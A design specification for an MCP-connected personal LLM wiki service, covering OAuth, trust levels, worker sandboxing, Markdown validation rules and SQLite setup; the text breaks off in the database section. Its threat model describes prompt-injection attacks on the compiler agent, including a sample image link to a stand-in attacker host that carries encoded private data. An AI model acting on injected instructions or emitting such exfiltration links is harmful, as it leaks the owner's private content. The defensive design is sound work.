# Lectern — Architecture & Design Specification

**Version:** v2.2 (Reusable, Topology-Independent Service Design)
**Date:** 2026-12-30
**Primary Stack:** Go (single static binary) · SQLite (FTS5 + WAL) · Git + GitHub PRs · Embedded OAuth 2.1 AS · Upstream OIDC · Streamable HTTP MCP

> **Scope:** This document specifies the reusable, environment-agnostic design of the LLM Wiki MCP service. Hostnames, network overlays, firewalls, storage mounts, and runtime-specific blueprints should be maintained in deployment-specific configuration outside this repository.

---

## 1. Overview & Core Design Invariants

This service implements a single-owner, multi-provider Karpathy-style **LLM Wiki** exposed over the **Model Context Protocol (MCP)**. Remote AI clients (e.g., Claude, ChatGPT, Gemini) and local CLI agents query and enqueue changes into a compiled, human-readable Markdown knowledge base (`raw/`, `wiki/`, `schema/`), while a single-writer daemon (`lectern-server`) manages Git transactions, deterministic validation, indexing, and GitHub synchronization. LLM compilation, adversarial review, and incremental consolidation run on an isolated worker host (`lectern worker`) that interacts solely over a scoped, TLS-protected worker API and HTTP MCP endpoint.

### Core Design Invariants

1. **Plain Markdown in Git is the sole authoritative source of truth.** Every wiki page, schema, generated index/log, and text source is stored on disk and in Git as standard CommonMark/GFM Markdown (`.md`) with canonical YAML frontmatter and standard inline relative Markdown links. No ASTs, opaque binary document formats, or DB-only metadata are persisted as authoritative state.
2. **Single-writer origin ownership.** Only `lectern-server` mutates the canonical Git repository, ephemeral worktrees, SQLite databases, and GitHub remote. Remote MCP clients and local worker harnesses never touch `.git`, `raw/`, `blobs/`, or SQLite directly.
3. **Strict separation of derived vs. durable state.** `index.db` (FTS5 search, graph edges, aliases, headings, optional similarity index) is 100% derived from the Git tree and deterministically rebuildable via `lectern reindex`. `state.db` holds durable operational state (job queue, audit events, hashed PATs, OAuth grants, GitHub sync cursors).
4. **Hard deterministic validation gates precede every commit.** Prompt instructions in `schema/SCHEMA.md` guide synthesis quality but are never relied upon for invariants. Every mutation passes Go-enforced Tier 1 validation before reaching `main` or opening a Tier C PR. Autonomous workers cannot modify `schema/`, alter/delete existing `raw/` records, or edit server-generated indices/logs.
5. **Zero-trust boundaries across untrusted inputs and worker hosts.** Content provenance (`effective_trust`) is decoupled from actor trust (`Principal.TrustLevel`); any `external_untrusted` source—regardless of who submitted it—must pass fresh-context read-only Tier B adversarial review before *any* wiki page (including `wiki/sources/<slug>.md`) lands on `main`. Untrusted content cannot inject external image exfiltration beacons or unsafe HTML, and worker hosts hold zero credentials or network access beyond the worker MCP endpoint and configured LLM provider API.

---

## 2. Logical Architecture & Trust Boundaries

### Component Topology

```text
  External Clients                 TLS Edge Reverse Proxy            Origin Host (`origin-host`)
  ┌───────────────────┐            ┌──────────────────────────┐      ┌──────────────────────────────────────────────────┐
  │ Remote AI Clients │            │ Reverse Proxy (HTTPS)    │      │ lectern-server (single Go binary)                   │
  │ (Claude, ChatGPT, ├──HTTPS────▶│ • TLS termination        ├─────▶│ • :8080 Public MCP (/mcp) + Web UI + OAuth/OIDC  │
  │  Gemini)          │  443       │ • Streamable HTTP pass   │      │ • :8081 Private TLS Worker API + /worker/mcp     │
  │ Owner Browser     │            │ • Isolated access logs   │      │ • Canonical Git repo + ephemeral worktrees       │
  └───────────────────┘            │   (no 401/4xx IP bans)   │      │ • index.db (derived) + state.db (durable)        │
                                   └──────────────────────────┘      │ • blobs/sha256/ (content-addressed store)        │
  Optional Internal Clients                                          └──────────┬────────────────────────────▲──────────┘
  ┌───────────────────┐                                                         │                            │
  │ Local CLI Agents  ├──HTTPS (internal PAT-only /mcp route)───────────────────┘                            │
  └───────────────────┘                                                                                      │
                                                                                                             │ Private TLS
  Isolated Worker Host (`worker-host`)                                                                       │ (or mTLS)
  ┌──────────────────────────────────────────────────────────┐                                               │
  │ lectern worker (dedicated unprivileged UID, OS sandbox)     ├───────────────────────────────────────────────┘
  │ • Polls/claims jobs from :8081/internal/jobs/*           │   LECTERN_WORKER_SECRET + source IP allowlist
  │ • Spawns sandboxed agent harness in empty temp HOME      │   + per-job ephemeral Bearer token (`lectern_job_*`)
  │ • Zero repo/DB mounts, zero Git/GitHub/OIDC credentials  │
  └──────────────────────────────────────────────────────────┘
```

Outbound connections from `origin-host` are restricted to the Git remote (e.g., GitHub API/HTTPS) and the configured upstream OIDC provider. Outbound connections from `worker-host` are restricted to `origin-host:8081` and the configured LLM provider API endpoints.

### Edge Reverse Proxy Contract (Generic)

Any TLS reverse proxy fronting `lectern-server` (`:8080`) must satisfy the following requirements:

* **Expected `401` handshakes:** Per RFC 9728, unauthenticated `/mcp` requests return `401 Unauthorized` with a `WWW-Authenticate` header to trigger OAuth discovery. Access logs for `/mcp`, `/.well-known/*`, and `/oauth/*` must be excluded from aggressive `4xx`/auth-failure IP-ban rules.
* **Shared egress IPs & pre-auth rate limiting:** Hosted AI platforms emit remote MCP calls from small shared IP pools. Do not apply tight per-IP rate limits or interactive bot challenges to `/mcp` or `/.well-known/*`. Authenticated `/mcp` traffic is rate-limited inside `lectern-server` keyed by principal (`grant_id` / `pat_id`), while unauthenticated `/oauth/*` and `/auth/*` endpoints enforce pre-auth IP + global token-bucket rate limiters inside `lectern-server` (preventing DCR/CIMD/fsync floods against `state.db`).
* **Streamable HTTP support:** Use HTTP/1.1 upstream connections with `Connection ""`, disable response buffering/caching (`proxy_buffering off`), configure long read/send timeouts (≥ 300s), and pass through `Authorization`, `WWW-Authenticate`, `Mcp-Session-Id`, `Mcp-Protocol-Version`, `X-Real-IP`, `X-Forwarded-For`, and `X-Forwarded-Proto`.
* **Idle SSE keepalives:** To survive intermediate NATs, PPPoE links, and provider proxies that drop silent TCP streams before 300s, `lectern-server` emits SSE comment keepalive frames (`: keepalive\n\n`) every 25–30 seconds on open streaming responses.
* **Body size limits:** Cap JSON-RPC `/mcp` request bodies at a modest limit (e.g., `4m`) to avoid JSON heap amplification. Binary attachments upload separately via streaming HTTP `POST /api/v1/blobs` (configurable cap, e.g., `50m`).

### Prompt-Injection & Exfiltration Threat Model

| Attack Vector | Impact If Unmitigated | Mitigation Enforced by Service |
| :--- | :--- | :--- |
| **Second-order wiki poisoning & transitive laundering** | Untrusted `raw/` source—even if submitted by the owner via Web UI or CLI PAT—instructs `compiler` to append fabricated facts or adversarial instructions to `wiki/` pages, or writes an unreviewed `wiki/sources/<slug>.md` later absorbed into existing pages by consolidation. | Decouple actor trust (`Principal.TrustLevel`) from content provenance (`Payload.SourceTrust`): compute `effective_trust = min(Principal.TrustLevel, Payload.SourceTrust)`. Any `wiki_submit_source` with a non-empty `source_uri` (or lacking explicit `self_authored: true` from an `owner_trusted` principal) defaults to `external_untrusted`. **Every** job with `effective_trust == external_untrusted`—including initial `wiki/sources/<slug>.md` creation—requires read-only Tier B adversarial review before any file lands on `main`. |
| **External patch compiler bypass** | Remote OAuth connector uses `wiki_propose_patch` to rewrite up to 19.9% of any page per call via deterministic `git merge-file`, bypassing both `compiler` and `reviewer`. | Fast-path Tier A deterministic auto-commit on `wiki_propose_patch` is restricted to `owner_trusted` principals (e.g., owner CLI/PAT). Patches from external OAuth connectors or `external_untrusted` PATs always route through Tier B review. |
| **External image exfiltration** | Prompt-injected `compiler` reads unrelated private wiki pages and embeds `![](https://attacker.tld/?d=<encoded>)`, exfiltrating secrets when rendered in a browser or PR diff. | `T1-LINKS` hard-rejects all external Markdown image embeds (`![...](http(s)://...)`) and restricts rendered images to local verified repo/blob paths (or disallows images entirely under strict policy). |
| **Same-origin Web UI XSS** | Stored malicious HTML, `javascript:`/`data:` URI, or inline script executes on the exact origin holding `__Host-wiki_session` (`wiki:admin`) and `/oauth/consent`, yielding full admin and OAuth consent compromise. | `goldmark` renders strictly without `html.WithUnsafe()`, output passes through a strict `bluemonday` allowlist sanitizer, and HTTP responses enforce `Content-Security-Policy: default-src 'self'; img-src 'self'; script-src 'self'; style-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'self'` with zero inline JS. |
| **Worker credential theft** | Prompt-injected agent harness inspects OS `$HOME`, SSH keys, global CLI plugins/skills, or lateral LAN hosts. | `lectern worker` runs under a dedicated unprivileged OS UID with isolated per-job `HOME`, empty sandbox working directory, OS-level network restrictions, and zero host/repo/GitHub credentials. |

---

## 3. Authentication, Authorization & OAuth 2.1 Architecture

### Unified Principal Model

Every authenticated request resolves server-side to an immutable `Principal` struct before reaching any handler:

```go
type Principal struct {
    ActorID    string   // e.g. "owner", "claude-connector", "cli-laptop", "job:<id>"
    Provider   string   // e.g. "oidc-owner", "oauth:<client_id>", "pat:<label>", "worker-ephemeral"
    AuthMethod string   // "session" | "oauth2" | "pat" | "worker_token"
    TrustLevel string   // "owner_trusted" | "external_untrusted"
    Scopes     []string // subset of wiki:read, wiki:propose, wiki:ingest, wiki:admin
    GrantID    string   // rate-limit & audit correlation key
}
```

**Hard rule:** Tool inputs never accept `author`, `provider`, or `actor_id` overrides for attribution or authorization. `Principal.TrustLevel` measures *actor trust* only; for submitted sources, `lectern-server` computes content provenance as `effective_trust = min(Principal.TrustLevel, Payload.SourceTrust)`—callers may voluntarily *downgrade* provenance (defaulting to `external_untrusted` for external sources), never upgrade above `Principal.TrustLevel`. Git commit trailers, job metadata, and audit logs always populate actor identity from the verified `Principal`.

### Authentication Surfaces

#### A. Human Web UI — Upstream OIDC
* Endpoints: `GET /auth/oidc/login`, `GET /auth/oidc/callback`, `POST /auth/logout` on `https://wiki.example.com`.
* Flow: Standard OIDC Authorization Code + PKCE (`coreos/go-oidc`) against any standards-compliant provider (Google, GitHub, etc.). Verifies ID token signature, `iss`, `aud`, `nonce`, `email_verified == true`, and hard-allowlists the owner's immutable `sub` claim (and exact email).
* Session: 256-bit random session ID stored server-side in `state.db` (or encrypted stateless store), issued via `__Host-wiki_session` cookie (`HttpOnly`, `Secure`, `SameSite=Lax`). Mutating browser routes enforce `Origin` / `Sec-Fetch-Site` checks and anti-CSRF tokens. Assigns `trust_level: "owner_trusted"` and scope `wiki:admin`.

#### B. Remote AI Connectors — Embedded OAuth 2.1 Authorization Server

For v1, `lectern-server` runs a single, compact (~500 LoC) built-in single-owner OAuth 2.1 Authorization Server backed directly by `state.db` and authenticated via the owner's upstream OIDC browser session. This eliminates external IdP/Postgres containers, a second public hostname, and cross-service consent bridges while keeping the service self-contained and reusable.

* **Discovery:** Exposes `/.well-known/oauth-protected-resource` (RFC 9728) and `/.well-known/oauth-authorization-server` (RFC 8414) on `https://wiki.example.com`. The RFC 8414 metadata JSON **must** include `"client_id_metadata_document_supported": true` (otherwise CIMD clients such as Claude.ai skip CIMD and fall back to disabled DCR):
  ```json
  {
    "issuer": "https://wiki.example.com",
    "authorization_endpoint": "https://wiki.example.com/oauth/authorize",
    "token_endpoint": "https://wiki.example.com/oauth/token",
    "client_id_metadata_document_supported": true,
    "response_types_supported": ["code"],
    "grant_types_supported": ["authorization_code", "refresh_token"],
    "code_challenge_methods_supported": ["S256"],
    "scopes_supported": ["wiki:read", "wiki:propose", "wiki:ingest", "offline_access"],
    "token_endpoint_auth_methods_supported": ["none", "client_secret_basic", "client_secret_post"]
  }
  ```
* **Client identification (all 3 patterns supported):**
  1. **Client ID Metadata Documents (CIMD):** URL-based `client_id` fetched over HTTPS in `allowlist` mode (configurable URL patterns for vetted providers). Use a custom `http.Transport` with `CheckRedirect` rejecting **all** HTTP redirects (CIMD endpoints must return `200 OK` directly) and a `net.Dialer.Control` hook inspecting the **post-DNS-resolution IP** to reject all non-global addresses (loopback, RFC1918, CGNAT `100.64.0.0/10`, IPv4/IPv6 link-local `169.254.0.0/16` & `fe80::/10`, IPv6 ULA `fc00::/7`, multicast, unspecified), with strict timeout and response-body caps.
  2. **Dynamic Client Registration (RFC 7591):** Defaults to **`disabled`** (toggleable to `allowlist_redirects` or `enabled` temporarily during client enrollment). When enabled, protect `POST /oauth/register` with pre-auth IP + global token-bucket rate limiters and auto-purge unconsented `client_kind = 'dcr'` rows with zero approved grants after `1h` to protect `state.db` (`synchronous = FULL`) from table-growth and fsync floods.
  3. **Pre-registered static clients:** Managed via CLI (`lectern oauth-client add|list|remove`) or Web UI for connectors requiring explicit `client_id`/`client_secret` and fixed redirect URIs.
* **Pre-auth abuse controls:** Apply IP + global token-bucket rate limiters across `/oauth/authorize` (CIMD fetches), `/oauth/token`, `/oauth/register`, and `/auth/oidc/login`.
* **OAuth 2.1 invariants:**
  * Mandatory PKCE with `S256`.
  * Strict exact-match `redirect_uri` validation and atomic single-use authorization codes.
  * RFC 9207 `iss` parameter returned in authorization responses (prevents client-ID churn on clients that key registration state on `iss`).
  * RFC 8707 Resource Indicators enforced on authorization and token requests; for single-resource `refresh_token` grants where real-world clients omit `resource`, automatically bind `aud` to the configured sole MCP resource URI (`https://wiki.example.com/mcp`) rather than failing refresh.
  * Short-lived asymmetric JWT access tokens (**ES256 or EdDSA, `15m` TTL**) embedding `jti`, **`gid`** (`oauth_refresh_tokens.family_id`), and **`cid`** (`client_id`), paired with rotating refresh tokens stored hashed in `state.db` (family-based reuse revocation). Signing key is stored (and auto-generated with mode `0600` on first boot if absent) at `${LECTERN_DATA_DIR}/config/oauth_signing_key.pem` with deterministic `kid` derived from the public JWK SHA-256 thumbprint.
  * Immediate grant/client revocation: check `jti`, `gid`, and `cid` against an in-memory revocation cache hydrated from `state.db` (updated immediately upon client/family revocation or refresh-token replay detection) so revoking a client or grant invalidates live 15m JWTs immediately without tracking every issued JWT in SQLite.
  * Token passthrough (accepting tokens minted for any other resource/audience) is strictly rejected.
* **Upstream OIDC login-bridge transaction binding & Consent UI:** When an unauthenticated `/oauth/authorize` request redirects through `/auth/oidc/login` → upstream OIDC → `/auth/oidc/callback` → `/oauth/consent`, persist the upstream OIDC `state`, `nonce`, PKCE `code_verifier`, and original `/oauth/authorize` parameters in a short-lived (`10m`) `oidc_transactions` row in `state.db` bound to an AEAD-sealed `__Host-wiki_oidc_tx` (`HttpOnly`, `Secure`, `SameSite=Lax`) cookie—preventing Login-CSRF and surviving server restarts. `/oauth/consent` displays client display name, verified `client_id` (URL domain for CIMD), requested scopes, and target `resource`. All tokens minted through external OAuth connectors default to `trust_level: "external_untrusted"` unless explicitly elevated per client by the owner.

*Extension seam:* `/mcp` validates bearer credentials through a minimal `TokenVerifier` interface (`Verify(ctx, token) -> (Principal, error)`) shared by PATs and embedded JWTs. External OAuth 2.1 IdP support (JWKS-based verification) is intentionally deferred as optional future work.

**RFC 9728 Discovery Contract:**
Unauthenticated requests to `https://wiki.example.com/mcp` return:

```http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer resource_metadata="https://wiki.example.com/.well-known/oauth-protected-resource"
```

```json
{
  "resource": "https://wiki.example.com/mcp",
  "authorization_servers": ["https://wiki.example.com"],
  "scopes_supported": ["wiki:read", "wiki:propose", "wiki:ingest", "offline_access"],
  "bearer_methods_supported": ["header"]
}
```

*(Keep advertised scopes minimal; omit unused `openid`/`email`/`profile` scopes to avoid unnecessary consent screens across AI clients.)*

#### C. Local & Headless Agents — Scoped PATs
* Format: `lectern_pat_<32-byte-base64url>`, prefix-routed for fast lookup.
* Storage: SHA-256 hash, display prefix, unique `label`, `scopes_json`, `trust_level` (`owner_trusted` or `external_untrusted`), `created_at`, `expires_at`, `last_used_at`, and `revoked_at` in `state.db`.
* Lifecycle: Minted/revoked via Web UI or `lectern token create --label <name> --scopes wiki:read,wiki:propose --trust owner_trusted [--ttl 90d]`. Immediate revocation with zero external round-trips.

#### D. Internal Worker Auth (`:8081` over TLS / optional mTLS)
* **Control plane (`/internal/jobs/*`):** TLS listener authenticated via constant-time comparison against `LECTERN_WORKER_SECRET` (mode `0600`) **plus** source IP allowlist matching the worker host (optionally paired with mutual TLS client certificates). Serve TLS using a **`tls.Config.GetCertificate` callback with cached `mtime`-based hot reloading** so automated certificate renewals apply without restarting `lectern-server`. Run `lectern-server` as a non-root UID with read-only group access to the TLS private key.
* **Worker MCP plane (`/worker/mcp`):** Authenticated via an in-memory 256-bit ephemeral token (`lectern_job_<random>`) minted on job lease and bound strictly to:
  ```go
  type JobSession struct {
      JobID        string
      Role         string // "compiler" | "reviewer" | "consolidator"
      WorktreePath string // server-side isolated worktree path
      Deadline     time.Time
      MaxToolCalls int
      ToolCalls    atomic.Int32
  }
  ```
  Revoked immediately on completion, cancellation, timeout, or server restart.

### Scope Matrix

| Scope | Typical Principal | Permitted Operations |
| :--- | :--- | :--- |
| `wiki:read` | OAuth connectors, PATs | `wiki_get_index`, `wiki_get_schema`, `wiki_search`, `wiki_get_page`, `wiki_get_neighbors`, `wiki_get_change_status`, MCP Resources |
| `wiki:propose` | OAuth connectors, PATs | `wiki_propose_knowledge`, `wiki_propose_patch` (enqueue only; never mutates repo directly) |
| `wiki:ingest` | Trusted OAuth connectors, PATs | `POST /api/v1/blobs` (streaming binary upload), `wiki_submit_source` |
| `wiki:admin` | Upstream OIDC Web UI, local CLI | PAT/OAuth client management, queue control, Tier C approve/reject, manual consolidation trigger, reindex, blob GC |

---

## 4. Repository Layout, Content-Addressed Blobs & Persistence

### Filesystem Layout (`${LECTERN_DATA_DIR}`)

```text
${LECTERN_DATA_DIR}/
├── repo/                              # Canonical Git repository (synced to private Git remote)
│   ├── .git/
│   ├── schema/                        # Protected control files (human / Tier C PR only)
│   │   ├── SCHEMA.md                  # Authoritative taxonomy, conventions, synthesis rules
│   │   └── policy.yaml                # Machine-readable Tier 1 rules & Tier A/B/C thresholds
│   ├── raw/                           # Immutable sources (100% server-materialized; read-only to workers)
│   │   └── YYYY/MM/
│   │       └── <slug>--<hash8>.md     # Text/Markdown source OR metadata stub referencing blobs/
│   └── wiki/                          # Compiled Markdown knowledge base
│       ├── index.md                   # SERVER-GENERATED bounded top-level topic directory
│       ├── indices/                   # SERVER-GENERATED per-type/per-tag sub-indices
│       │   ├── entities.md
│       │   ├── concepts.md
│       │   ├── sources.md
│       │   ├── syntheses.md
│       │   └── hubs.md
│       ├── logs/                      # SERVER-GENERATED monthly commit/consolidation digests
│       │   └── YYYY-MM.md
│       ├── entities/                  # LLM-maintained entity pages
│       ├── concepts/                  # LLM-maintained concept pages
│       ├── sources/                   # One distilled summary page per raw/ item
│       ├── syntheses/                 # Cross-cutting analyses, comparisons, query writebacks
│       └── hubs/                      # LLM-maintained topic hub pages (`type: hub`)
├── blobs/                             # Out-of-Git content-addressed binary store
│   └── sha256/
│       └── <aa>/<bb>/<full-sha256>    # Immutable archival attachments (mode 0444)
├── worktrees/                         # Ephemeral per-job git worktrees (reconciled on startup)
├── db/
│   ├── index.db                       # Derived SQLite DB (FTS5 + graph; 100% rebuildable)
│   └── state.db                       # Durable SQLite DB (jobs, events, PATs, OAuth, sync)
└── config/
    ├── oauth_signing_key.pem          # Auto-generated Ed25519/ECDSA JWT signing key (0600)
    └── server.env                     # Secrets (OIDC, Git token, worker secret; 0600)
```

### Server-Generated Indices & Monthly Logs (Zero Hotspot Contention)

To prevent merge conflicts across concurrent jobs and open Tier C PRs—and to keep `wiki_get_index` bounded as the wiki grows past 1,000+ pages—**LLM workers and external patches are strictly forbidden from editing `wiki/index.md`, `wiki/indices/**`, or `wiki/logs/**`**.

During commit finalization inside the repo commit mutex, `lectern-server` deterministically:
1. Generates `wiki/index.md` as a bounded summary (page counts per type, links to `wiki/indices/<type>.md`, recent highlights, unresolved red-link count) rather than listing every page inline.
2. Regenerates affected `wiki/indices/<type>.md` files sorted canonically from page frontmatter (`title`, `status`, `summary`, `updated`).
3. Appends a compact structured entry to `wiki/logs/YYYY-MM.md` derived from Git commit trailers (`Change-Id`, `Submitted-By`, `Review-Tier`, summary, touched pages).

* **Single commit for local writes:** Local Tier A/B commits stage updated `wiki/index.md`, `wiki/indices/<type>.md`, and `wiki/logs/YYYY-MM.md` into the **same single commit** as the wiki change.
* **Post-pull sync for remote merges:** Tier C PR branches omit generated indices/logs to avoid merge conflicts. After pulling newly merged remote commits on `origin/main` (e.g., GitHub-merged Tier C PRs or manual commits), `lectern-server` checks under the repo mutex whether generated indices/logs differ from `HEAD`; if stale, it commits and pushes one deterministic `wiki: update generated indices` commit carrying trailer `Generated-Sync: true` (ignored by pollers so it never self-triggers).

### Binary Ingestion, Extraction Boundary & Blob Garbage Collection

* **No large base64 in JSON-RPC (endpoint audience):** `wiki_submit_source` accepts UTF-8 Markdown/plain text/pre-extracted text directly (capped at `max_inline_source_bytes`, default `2 MiB`)—this is the primary path for hosted remote MCP chat clients, which do not have raw bearer-token access for out-of-band HTTP uploads and extract attachment text in-context. Optional archival binary attachments are uploaded separately via streaming HTTP `POST /api/v1/blobs` (serving the **Web UI and local CLI `lectern ingest`**, requiring `wiki:ingest`), which streams straight to a temp file, computes SHA-256 on the fly, enforces a strict MIME allowlist and `max_blob_size_bytes` (default `25 MiB`), checks `max_blobs_bytes` total quota, and atomically moves into `blobs/sha256/<aa>/<bb>/<hash>` (`0444`). When deduplicating an already-existing blob hash, `POST /api/v1/blobs` **must touch `mtime` (`os.Chtimes` to `time.Now()`)** so an unreferenced blob re-uploaded near its GC cutoff cannot be swept before `wiki_submit_source` commits its referencing job row. This eliminates base64 JSON heap amplification.
* **No untrusted binary parsing in-process:** `lectern-server` never parses PDFs, Office documents, images, or audio in-process (avoiding decompression bombs and parser CVEs inside the privileged origin).
  * **v1 contract:** Clients submit UTF-8 Markdown, plain text, sanitized HTML-to-text, or pre-extracted text (optionally accompanied by an uploaded `blob_sha256` for archival).
  * **v2 optional extraction:** Binary-to-text extraction runs in an isolated, memory/CPU/time-capped, network-disabled subprocess or container invoked by `lectern worker` (fetching the blob via `:8081`), never inside `lectern-server`.
* **Reference-counted blob GC (`lectern gc-blobs` / daily sweep):** Computes the union of `blob_sha256` referenced in committed `raw/**` frontmatter and active (`queued`/`leased`/`review_queued`/`review_leased`/`commit_ready`/`awaiting_human`/`revision_needed`) jobs in `state.db`. Deletes unreferenced files in `blobs/sha256/` whose `mtime` exceeds `blob_gc_grace_period` (default `7d`).

### Backup & Recovery Matrix

| Path | Git Remote | Durable Snapshot Backup | Recovery Behavior |
| :--- | :--- | :--- | :--- |
| `${LECTERN_DATA_DIR}/repo/` | **Yes** (private repo) | **Yes** | Dual backup; authoritative source |
| `${LECTERN_DATA_DIR}/blobs/` | No (avoids Git bloat) | **Yes** (critical) | Restored directly; verified by SHA-256 path |
| `${LECTERN_DATA_DIR}/db/state.db` | No | **Yes** (SQLite `.backup` pre-hook) | Preserves PAT hashes, OAuth clients/grants, jobs, sync cursors |
| `${LECTERN_DATA_DIR}/config/server.env` & `oauth_signing_key.pem` | No | **Yes** (encrypted secret backup) | Signing key loss invalidates live 15m JWTs; Git/OIDC secrets required |
| `${LECTERN_DATA_DIR}/db/index.db` | No | **Exclude** | Rebuilt deterministically from `repo/` via `lectern reindex` |
| `${LECTERN_DATA_DIR}/worktrees/` | No | **Exclude** | Ephemeral scratch state; cleaned on startup |

---

## 5. Markdown Format, Ephemeral AST & Tier 1 Validation Gate

All repository files are standard CommonMark/GFM Markdown with YAML frontmatter. `goldmark` parses into an AST **strictly in memory** for indexing, validation, and structural inspection; untouched prose, tables, and list formatting are never wholesale re-serialized.

### Canonical YAML Frontmatter Schemas

**`wiki/` pages** (keys serialized in canonical sorted order shown below):

```yaml
---
aliases:
  - mvcc
  - postgres-mvcc
created: 2026-12-30
sources:
  - ../../raw/2026/12/postgres-internals--a1b2c3d4.md
status: active               # active | stub | deprecated | disputed
summary: "One-sentence summary used in generated indices and search results."
tags:
  - databases
  - storage-engines
title: "PostgreSQL MVCC"
type: concept                # entity | concept | source | synthesis | hub
updated: 2026-12-30
---
```

**`raw/` source files** (immutable after creation):

```yaml
---
blob_mime: application/pdf   # optional; present only when blob_sha256 is set
blob_sha256: ""              # optional; 64-char hex digest in blobs/sha256/
ingested_at: 2026-12-30T14:22:00Z
source_uri: "https://example.org/paper"
submitted_by: "owner"
title: "PostgreSQL Internals"
trust_level: external_untrusted  # computed effective_trust: min(actor, source)
---
```

### Standard Relative Markdown Link & Embed Rules

* **Internal links:** Inline relative CommonMark paths using POSIX forward slashes and explicit `.md` extensions (e.g., `[PostgreSQL](../entities/postgresql.md)` or angle-bracketed `[PostgreSQL](<../entities/postgresql.md>)`).
* **Canonical graph key:** Resolve relative URLs against the source file's directory with `path.Clean` into a repo-root-relative path (`wiki/entities/postgresql.md`), storing `#fragment` separately.
* **No reference-style internal links:** Reference-style link definitions (`[text][id]` / `[id]: ../entities/foo.md`) targeting `wiki/` or `raw/` are forbidden in `T1-LINKS` so CommonMark inline destination byte-span rewriting remains unambiguous.
* **No external image embeds or active URI schemes:** External Markdown images (`![alt](https://...)` / `http://...`) and any `javascript:` / `data:` / `vbscript:` URIs are hard-rejected to block zero-click exfiltration and stored XSS.
* **Path traversal & unresolved targets:** Links escaping `wiki/` or `raw/` (or targeting `schema/` / `.git/` / absolute paths) are hard-rejected. Broken `raw/` links and missing `sources:` entries are hard-rejected. Unresolved `wiki/` links ("red links") are allowed and recorded with `resolved = 0`.

### Tier 1 Deterministic Validation Rules (`internal/markdown` + `schema/policy.yaml`)

| Rule ID | Check | Action |
| :--- | :--- | :--- |
| `T1-PATH` | Path matches role allowlist. Blocks **all** `/worker/mcp` mutations to `schema/**`, **`raw/**` (100% server-materialized, read-only to all worker roles)**, `wiki/index.md`, `wiki/indices/**`, and `wiki/logs/**`. | Hard reject |
| `T1-FM-SCHEMA` | Valid YAML frontmatter, required keys present, valid enums (`type`, `status`, `trust_level`), ISO-8601 dates, lowercase kebab-case `tags`, sorted deduplicated `aliases`/`tags`, canonical key order. | Hard reject (auto-sort keys/lists when unambiguous) |
| `T1-SLUG` | Lowercase ASCII kebab-case filename (`^[a-z0-9][a-z0-9-]*\.md$`) inside approved subdirectories: `wiki/{entities,concepts,sources,syntheses,hubs}/`. | Hard reject |
| `T1-ALIAS-UNIQ` | Global uniqueness across all `wiki/` subdirectories using canonical `normAlias(s)` (Unicode NFC → lowercase → trim → collapse internal whitespace/underscores/hyphens to `-`) over the union of explicit `aliases`, `title`, and filename stem (evaluated against `index.db` **with dirty worktree overlay**). | Hard reject |
| `T1-HEADING` | Exactly one H1 (`# ...`) matching frontmatter `title`; no skipped heading levels (e.g., H2 → H4). | Hard reject |
| `T1-LINKS` | Relative inline links only for `wiki/`/`raw/` (no reference-style internal links); no traversal; no external `![...](http...)` images; no `javascript:`/`data:` URIs; all `raw/` links and `sources:` entries exist; `wiki/` red links allowed as warnings. | Hard reject / Warn (`wiki/` red link) |
| `T1-RAW-BLOB` | Any `raw/` stub declaring non-empty `blob_sha256` resolves to an existing file in `blobs/sha256/`. | Hard reject |
| `T1-SIZE` | Soft warning above 350 lines (queued for consolidation split); hard ceiling at 800 lines except `type: hub` and server-generated `indices/`/`logs/`. | Warn (350) / Hard reject (800) |
| `T1-DELETE` | When `worktree_delete_file(path, replaced_by_paths)` supplies replacement targets: every target exists in the worktree, zero inbound links remain pointing to `path` (worktree-overlaid graph), and every `sources:` entry from `path` is retained across the union of `replaced_by_paths`. | Hard reject if violated (verified → Tier B; bare delete → Tier C) |
| `T1-SECRET` | Pure-Go deterministic scan across private key blocks/Age identities, provider tokens & webhook capability URLs, URI basic-auth passwords, Bearer headers, secret assignments (camelCase, prefixed env vars, quoted values), XML secret elements, and textual archival blobs (`text/*`, `application/json`, `application/xml`, `+json`/`+xml` declared or sniffed). Emits zero-entropy `[REDACTED]` diagnostics. Path-only exemptions via `secret_ignore_paths` in `schema/policy.yaml`. | Hard reject across Gates 1–3; Gate 4 in-place retry then fail-closed `t1_secret_quarantined` |

### Atomic `rename_page` & Mask-Based CommonMark/GFM Inline Span Scanner

Because `goldmark`'s inline `ast.Link` nodes lack exact destination byte offsets **and** GFM `ast.TableCell` nodes return empty `Lines()` segments (causing `node.Lines()`-driven scanners to silently miss links inside Markdown tables), link rewriting uses:
1. A **worktree-aware graph overlay** combining `index.db` with all dirty (added/modified/deleted/renamed) files currently inside the job's worktree, so multi-rename consolidation jobs never miss uncommitted links created earlier in the same session.
2. **Excluded-interval byte masking:** Walk the `goldmark` AST to collect excluded block byte ranges (YAML frontmatter, fenced/indented code blocks, raw HTML blocks), invert to produce scannable ranges covering prose, headings, lists, blockquotes, **and GFM table cells**, and run a single-pass CommonMark inline scanner that skips inline backtick code spans and raw inline HTML while locating inline link destinations (handling backslash escapes, balanced parentheses, angle-bracketed `<...>` destinations, and preserving `#fragment` suffixes verbatim).
3. Exact reverse-order byte-span replacements so untouched prose bytes remain identical and Git diffs stay minimal. Outbound links and `sources:` frontmatter paths inside the moved file are recomputed relative to the new directory depth in the same operation.

---

## 6. SQLite Database Schemas & Connection Pool Policy

Both databases use `modernc.org/sqlite` (pure Go, zero CGO, FTS5 enabled).

### DSN & Connection Pool Policy

Because `database/sql` opens multiple pooled connections, running `PRAGMA` statements once after `sql.Open` leaves newly opened connections with `foreign_keys = OFF` and `busy_timeout = 0`. Configure every connection via the DSN and split read/write pools. **Always open the writer pool first and run schema migrations (creating the database file and enabling WAL mode) before opening the `mode=ro` reader pool**, avoiding `SQLITE_CANTOPEN` on first boot:

* **`state.db` (durable, low write rate, power-loss safe):**
  * Writer pool (`MaxOpenConns(1)`): `file:${LECTERN_DATA_DIR}/db/state.db?_pragma=journal_mode(WAL)&_pragma=synchronous(FULL)&_pragma=foreign_keys(1)&_pragma=busy_timeout(5000)&_txlock=immediate`
  * Reader pool (`MaxOpenConns(4)`): `file:${LECTERN_DATA_DIR}/db/state.db?mode=ro&_pragma=busy_timeout(5000)&_pragma=query_only(1)&_pragma=foreign_keys(1)`
* **`index.db` (derived, rebuildable):**
  * Writer pool (`MaxOpenConns(1)`): `file:${LECTERN_DATA_DIR}/db/index.db?_pragma=journal_mode(WAL)&_pragma=synchronous(NORMAL)&_pragma=foreign_keys(1)&_pragma=busy_timeout(5000)&_txlock=immediate`
